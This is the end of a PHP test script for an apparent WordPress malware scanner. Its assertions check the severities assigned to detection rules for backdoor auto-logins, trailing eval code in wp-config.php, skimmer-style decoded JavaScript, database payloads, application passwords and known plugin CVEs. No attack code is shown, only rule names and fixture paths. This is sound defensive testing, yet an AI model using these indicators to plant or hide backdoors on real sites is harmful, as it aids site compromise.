check('trailing eval is critical', $sev('CFG-WPCONFIG-TRAILING-CODE', 'wp-config.php') === 'critical');
check('auto-login in uploads is critical', $sev('BEH-AUTO-LOGIN', 'wp-content/uploads/login.php') === 'critical');
check('auto-login in unverifiable plugin is low', $sev('BEH-AUTO-LOGIN', 'wp-content/plugins/member/member.php') === 'low');
check('auto-login in extra file of verifiable plugin is critical', $sev('BEH-AUTO-LOGIN', 'wp-content/plugins/ref/extra.php') === 'critical');
check('verified core file is not analyzed', !isset($found2['BEH-AUTO-LOGIN']['wp-includes/user.php']));
check('js in unverifiable theme is medium', $sev('JS-HIDDEN-REDIRECT', 'wp-content/themes/t2/js/s.js') === 'medium');
check('js in uploads is high', $sev('JS-DECODED-EXEC', 'wp-content/uploads/skim.js') === 'high');
check('recent admin app password is high', $sev('DB-APP-PASSWORD-RECENT', 'db:wp_usermeta/user_id=2/application_password/0') === 'high');
check('other user app password is low', $sev('DB-APP-PASSWORD', 'db:wp_usermeta/user_id=3/application_password/0') === 'low');
check('stored script analyzed', isset($found2['JS-DECODED-EXEC']['db:wp_options/stored_js']));
check('autoload is noted', strpos($found2['DB-OPTION-PAYLOAD']['db:wp_options/evil_widget']->title, 'Autoloaded') === 0);
check('page builder script in postmeta is quiet', !isset($found2['DB-POSTMETA-PAYLOAD']['db:wp_postmeta/2']));
check('spam comment skipped', !isset($found2['DB-COMMENT-PAYLOAD']['db:wp_comments/2']));
check('pending comment is low', $sev('DB-COMMENT-PAYLOAD', 'db:wp_comments/3') === 'low');
check('own admin email is quiet', !isset($found2['DB-ADMIN-EMAIL-DOMAIN']['db:wp_users/1']));
check('subscriber email is quiet', !isset($found2['DB-ADMIN-EMAIL-DOMAIN']['db:wp_users/3']));
check('draft spam not counted', strpos($found2['DB-SPAM-CONTENT']['db:wp_posts']->evidence, '3 posts') === 0);
check('own hidden link not counted', strpos($found2['DB-HIDDEN-LINKS']['db:wp_posts']->evidence, '1 post,') === 0);
$secretDump = json_encode($report2->toArray('info'));
check('secrets never reach the report', strpos($secretDump, 'SECRET-') === false);
$vuln = $found2['VULN-KNOWN']['wp-content/plugins/member'];
check('vulnerable plugin is at most medium', $vuln->severity === 'medium');
check('only in-range CVEs counted', strpos($vuln->evidence, 'CVE-2026-1') !== false && strpos($vuln->evidence, 'CVE-2026-2') === false && strpos($vuln->evidence, 'CVE-2026-5') === false);
check('fixed version shown', strpos($vuln->why, 'Update to 1.6') === 0);
check('core vulnerability checked', $sev('VULN-KNOWN', 'wp-includes/version.php') === 'low');
check('informational entries ignored', !isset($found2['VULN-KNOWN']['wp-content/plugins/ref']));
check('timeline records since', $report2->since === '2020-01-01');
check('timeline lists flagged code', in_array('wp-content/uploads/login.php', array_column($report2->timeline, 'path'), true));
check('timeline excludes verified files', !in_array('wp-includes/user.php', array_column($report2->timeline, 'path'), true));

$reportNoKey = (new Scanner($client2, Indicators::load(dirname(__DIR__) . '/rules/indicators.json'), null, new VulnerabilityFeed($site2 . '-empty', null)))->scan(Site::detect($site2), null);
check('no API key is reported, not a gap', strpos($reportNoKey->stats['vulnerabilities'], 'WORDFENCE_API_KEY') !== false && strpos(implode(' ', $reportNoKey->gaps), 'WORDFENCE') === false);

$futureRun = (new Scanner($client2, Indicators::load(dirname(__DIR__) . '/rules/indicators.json'), null, null, time() + 86400))->scan(Site::detect($site2), null);
check('timeline honors since', $futureRun->timeline === []);

$noRef = new FailingClient();
$noRefReport = (new Scanner($noRef, Indicators::load(dirname(__DIR__) . '/rules/indicators.json')))->scan(Site::detect($site2), null);
$noRefFound = [];
foreach ($noRefReport->findings() as $finding) {
    $noRefFound[$finding->rule][$finding->path] = $finding->severity;
}
check('core is not critical when checksums are unavailable', ($noRefFound['BEH-AUTO-LOGIN']['wp-includes/user.php'] ?? null) === 'low');

removeTree($site2);
removeTree($feedDir);
unlink($db2);

echo "{$passed} passed, " . count($failed) . " failed\n";
foreach ($failed as $name) {
    echo "  FAILED: {$name}\n";
}
exit($failed === [] ? 0 : 1);
